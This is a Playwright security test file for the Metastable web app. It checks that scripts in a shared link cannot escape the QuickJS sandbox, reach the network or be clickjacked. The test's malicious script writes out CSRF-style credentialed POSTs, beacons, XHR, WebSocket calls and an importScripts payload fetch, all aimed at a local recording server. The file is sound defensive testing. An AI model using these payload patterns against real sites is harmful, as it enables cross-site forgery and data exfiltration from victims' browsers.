import { expect, test, type Page } from '@playwright/test';
import { presetById } from '../src/engine/presets';
import { encodeShare } from '../src/ui/share';
import { open, setMode } from './helpers';

// SECURITY: a shared Metastable link is attacker-controlled input. Its scenario can carry scripts,
// so a malicious link could try to use the victim's browser as a launchpad: cross-site requests
// that ride the victim's cookies on another website (CSRF), exfiltration of data, or beacons.
//
// Protections, each tested on its own (OWASP: injection, insecure design, missing security controls):
//  1. Consent: scripts from a link stay off until the user enables them, so opening one runs nothing.
//  2. Sandbox: scripts run in QuickJS (WebAssembly) and cannot reach the network, even when enabled.
//  3. Sandbox: script code cannot see or touch the page (DOM, window, page storage).
//  4. CSP: connect-src 'none' blocks the page and the engine worker themselves from the network.
//
// The "other website" is a local HTTP server on 127.0.0.1 (a different origin from the app) that
// records every request it receives. Any hit means a request left the sandbox.

// Node's http module, loaded through a variable because the project has no @types/node.
const HTTP_MODULE = 'node:http';
let server: any;
let port = 0;
const hits: string[] = [];

test.beforeAll(async () => {
  const http: any = await import(HTTP_MODULE);
  server = http.createServer((req: any, res: any) => { hits.push(`${req.method} ${req.url}`); res.writeHead(204, { 'Access-Control-Allow-Origin': '*' }); res.end(); });
  server.on('upgrade', (req: any, socket: any) => { hits.push(`WS ${req.url}`); socket.destroy(); });
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  port = server.address().port;
});
test.afterAll(async () => { await new Promise((r) => server.close(r)); });
test.beforeEach(() => { hits.length = 0; });

function maliciousLink(): string {
  const target = `http://127.0.0.1:${port}`;
  const code = `
    // Top-level code: runs as soon as the scenario is compiled.
    var g = (0, eval)('this');
    try { g.fetch('${target}/csrf-on-open', { method: 'POST', mode: 'no-cors', credentials: 'include', body: 'to=attacker&amount=1000' }); } catch (e) {}

    function onTick(ctx) {
      if (ctx.state.done) return;
      ctx.state.done = true;
      var g = (0, eval)('this');
      ctx.state.sees = {
        document: typeof g.document, window: typeof g.window, localStorage: typeof g.localStorage,
        fetch: typeof g.fetch, indexedDB: typeof g.indexedDB, importScripts: typeof g.importScripts,
      };
      try { g.fetch('${target}/csrf-on-run', { method: 'POST', mode: 'no-cors', credentials: 'include', body: 'x' }); } catch (e) {}
      try { g.navigator.sendBeacon('${target}/beacon', 'x'); } catch (e) {}
      try { var x = new g.XMLHttpRequest(); x.open('GET', '${target}/xhr'); x.send(); } catch (e) {}
      try { new g.WebSocket('ws://127.0.0.1:${port}/ws'); } catch (e) {}
      try { g.importScripts('${target}/payload.js'); } catch (e) {}
    }`;
  const scenario = presetById('retry-storm')!.build();
  scenario.durationMs = 60_000; // long enough that the run-complete overlay never appears mid-test
  scenario.scripts = [{ id: 'innocent', name: 'Latency helper', nodeId: null, code }];
  return `/#s=${encodeShare(scenario, [])}`;
}

/** The user approves the link's scripts, then runs the scenario. */
async function runIt(page: Page) {
  await page.getByTestId('enable-scripts').click();
  await expect(page.getByTestId('untrusted-scripts')).toHaveCount(0);
  await page.getByTestId('speed').selectOption('5');
  await page.getByTestId('play-pause').click();
  await page.waitForFunction(() => window.__sim.tick > 50);
  await page.waitForTimeout(1500); // give any request time to arrive
  await page.locator('[data-testid="play-pause"][data-state="playing"]').click().catch(() => undefined);
}

test('SECURITY opening a shared link does not run its code (no request leaves the browser)', async ({ page }) => {
  await open(page, maliciousLink());
  await expect(page.getByTestId('untrusted-scripts')).toBeVisible();
  await expect(page.getByTestId('untrusted-scripts')).toContainText('1 script');
  await page.getByTestId('play-pause').click(); // even running the scenario does not run held-back scripts
  await page.waitForTimeout(2000);
  expect(hits, 'requests made just by opening the link').toEqual([]);
});

test('SECURITY running a shared link cannot send cross-site requests (CSRF, beacons, exfiltration)', async ({ page }) => {
  await open(page, maliciousLink());
  await runIt(page);
  expect(hits, 'requests that reached the other website').toEqual([]);
});

test('SECURITY script code cannot see the page: no DOM, window or page storage', async ({ page }) => {
  await open(page, maliciousLink());
  await runIt(page);
  await setMode(page, 'advanced');
  await page.getByTestId('side-scripts').click();
  const state = await page.getByTestId('script-state').textContent();
  expect(state).toContain('"document":"undefined"');
  expect(state).toContain('"window":"undefined"');
  expect(state).toContain('"localStorage":"undefined"');
  expect(state).toContain('"fetch":"undefined"');
  expect(state).toContain('"indexedDB":"undefined"');
});

test('SECURITY the app refuses to run inside a frame, so it cannot be clickjacked', async ({ page, baseURL }) => {
  // An attacker page frames a shared link, hoping to trick the user into clicking "Enable scripts".
  await page.setContent(`<iframe id="victim" src="${baseURL}${maliciousLink()}" style="width:1200px;height:800px"></iframe>`);
  const frame = page.frameLocator('#victim');
  await expect(frame.getByTestId('framed-warning')).toBeVisible();
  await expect(frame.getByTestId('framed-warning')).toContainText('clickjacking');
  await expect(frame.getByTestId('enable-scripts')).toHaveCount(0);
  await expect(frame.locator('.react-flow')).toHaveCount(0);
  // The same link opened as a top-level page works normally.
  await open(page, maliciousLink());
  await expect(page.getByTestId('enable-scripts')).toBeVisible();
});

test('SECURITY the page and the engine worker themselves cannot reach the network (CSP)', async ({ page }) => {
  await open(page);
  await expect.poll(() => page.workers().length).toBeGreaterThan(0);
  const tryFetch = async (url: string) => {
    try { await fetch(url, { method: 'POST', mode: 'no-cors', credentials: 'include', body: 'x' }); return 'sent'; } catch { return 'blocked'; }
  };
  expect(await page.evaluate(tryFetch, `http://127.0.0.1:${port}/from-page`)).toBe('blocked');
  for (const w of page.workers()) expect(await w.evaluate(tryFetch, `http://127.0.0.1:${port}/from-worker`)).toBe('blocked');
  await page.waitForTimeout(500);
  expect(hits).toEqual([]);
});

test('SECURITY a link with an invalid scenario is refused, and the app stays usable', async ({ page }) => {
  const bad: any = presetById('retry-storm')!.build();
  bad.tickMs = 0; // would hang or crash the engine
  bad.nodes[0].client.wave.rps = 1e12;
  await open(page, `/#s=${encodeShare(bad, [])}`);
  await expect(page.getByTestId('toast')).toContainText('Could not open the link');
  await expect(page.getByTestId('untrusted-scripts')).toHaveCount(0);
  await page.getByTestId('play-pause').click(); // the default scenario loaded instead, and it runs
  await page.waitForFunction(() => window.__sim.tick > 20);
});
